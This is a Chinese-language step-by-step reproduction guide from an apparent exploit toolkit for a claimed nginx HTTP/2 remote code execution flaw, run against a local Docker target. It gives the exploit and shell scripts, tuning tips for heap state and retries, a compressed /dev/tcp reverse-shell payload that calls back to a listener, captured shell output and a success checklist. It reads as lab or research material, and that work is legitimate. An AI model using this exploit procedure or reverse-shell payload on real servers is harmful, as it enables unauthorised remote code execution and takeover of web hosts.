# 完整复现步骤（环境部署 → 漏洞复现 → 判定）

> 全部命令仅针对 `127.0.0.1` 上的自建容器靶标。每步都给了**预期输出**与**判定点**。

---

## 步骤 0：环境自检

```bash
bash scripts/00-prereqs.sh
```

**必须满足**

| 检查 | 要求 | 实测 |
|---|---|---|
| Docker | 可用且能拉官方镜像 | 28.5.2 ✅ |
| `cc` | 编译 `streamer.c` | gcc 15.2 ✅ |
| CPython | ≥ 3.10（利用实现要求） | 3.13 ✅ |
| CPU | `avx512f` + `avx512vl` | Ryzen 9 9950X ✅ |
| 磁盘/带宽 | ≥ 5 GB 空闲；单次利用上行 ~120 GB | 需注意 |

缺 AVX-512 时**无法完成 RCE**（只能用 `--quick` 看 oracle 差异），这是硬约束。

---

## 步骤 1：拉取并锁定利用实现

```bash
bash scripts/05-fetch-exploit.sh
```

做的事情：`git clone` → `git checkout ebff45f1` → 校验工作区干净。
拉取后目录：`third_party/CVE-2026-123007/`（**不随包分发**，避免二次传播）。

---

## 步骤 2：部署靶标

```bash
bash scripts/10-setup-target.sh
```

内部动作：
1. `docker pull nginx@sha256:5ab5b0b0...`（**必须用 digest**，tag 已漂移）
2. 用 `conf/nginx.conf` 以只读方式覆盖 `/etc/nginx/nginx.conf`
3. 容器内生成自签证书（`/tmp/nginx-h2.{crt,key}`）
4. 启动 `nginx -g "daemon off;"`，映射 `127.0.0.1:19445 -> 443`

**判定点**
```bash
VERIFY=1 bash scripts/10-setup-target.sh      # 仅为"验证靶标可用"，会向 worker 发请求
curl -sk --http2 -D- -o /dev/null https://127.0.0.1:19445/index.html
# 期望：HTTP/2 200，content-length: 896
docker exec rapid7-nginx-h2-default nginx -v      # 期望 nginx/1.31.8
```

> ⚠️ **关键**：`curl` 会让 worker 处理请求，**改变其堆状态**，导致后续利用的 leak 与 golden profile 失配（实测报 `leak ambiguous: 0 candidates`）。
> 正确顺序：先用 `VERIFY=1` 确认靶标可用 → **再用 `VERIFY=0` 重建容器** → 立刻发起利用（`20/30` 脚本已内置 `VERIFY=0`，无需手动处理）。

---

## 步骤 3A：验证命令执行（marker 法）

```bash
bash scripts/20-exploit.sh 'touch /tmp/pwn-proof'
```

判定：
```bash
docker exec rapid7-nginx-h2-default stat -c '%u:%g %n' /tmp/pwn-proof
# 期望：101:101 /tmp/pwn-proof     ← 这才是"执行成功"的证据
```
> ⚠️ 日志里的 `payload dispatched` **只是发送成功**，不是执行成功。必须查 marker。

---

## 步骤 3B：拿到 TTY shell

```bash
bash scripts/30-get-shell.sh "id;tty;hostname"     # 批量取证
bash scripts/30-get-shell.sh                       # 交互接管
```

内部动作：重建靶标 → 探测 docker bridge 网关 → 起监听 → 打 exploit → 失败重试（默认 4 次）→ 回连后 `script -q -c /bin/bash /dev/null` 升级 PTY → marker 同步输出。

**实测输出**
```
[+] SHELL 回连：172.17.0.2:36678
[*] PTY: /dev/pts/0
[$] id
    uid=101(nginx) gid=101(nginx) groups=101(nginx)
[$] tty
    /dev/pts/0
```

**关键细节（都是踩过的坑）**
- 载荷必须回连 **docker bridge 网关**（`172.17.0.1`）；容器内 `127.0.0.1` 是容器自身，回连必然失败。
- `--cmd` 有 **120 字节**上限，载荷要压到 ~50B：`bash -c 'bash -i >& /dev/tcp/<GW>/<PORT> 0>&1'`。
- 每次尝试要**重建容器**（重置 worker 与堆状态），否则命中率显著下降。

---

## 步骤 4：清理

```bash
bash scripts/99-cleanup.sh
```
移除容器、监听进程、`streamer`，保留证据日志。

---

## 复现记录（本工具包实测）

| # | 目标形态 | 动作 | 结果 |
|---|---|---|---|
| 1 | 默认 `user nginx;` | `touch /tmp/rapid7-nginx-h2-proof-01` | ✅ marker `101:101` |
| 2 | 默认 | `id;uname -r;hostname` 写入 `/tmp/p02.txt` | ✅ `uid=101(nginx)`，内核 `6.19.14+kali-amd64` |
| 3 | `user root;`（对照） | `touch /tmp/proof-root.txt` | ✅ marker `0:0`（说明执行身份 = worker 用户） |
| 4 | 默认 | TTY shell | ✅ `/dev/pts/0`，`uid=101(nginx)` |

**耗时**：单次 105–115 秒（15 GiB 载体 ~28s + 85.9 亿帧重放 + 派发）。
**成功率**：约 3/4 首次命中；失败为 `auxiliary pin N failed`（堆布局概率性）。

---

## 判定清单（照此逐项打勾即可）

- [ ] 靶标 `nginx -v` = 1.31.8，`curl --http2` 返回 200
- [ ] worker 运行用户符合目标形态（`nginx` 或 `root`）
- [ ] exploit 输出包含 `Sent 15 GiB fixed carrier`、`Replayed ... WINDOW_UPDATE`、`Captured ... byte memory disclosure`、`Resolved libc system`、`Dispatched payload`
- [ ] **marker 文件存在**，且 `stat` 属主 = worker 用户（默认 `101:101`）
- [ ] （可选）TTY shell 中 `tty` 返回 `/dev/pts/N`
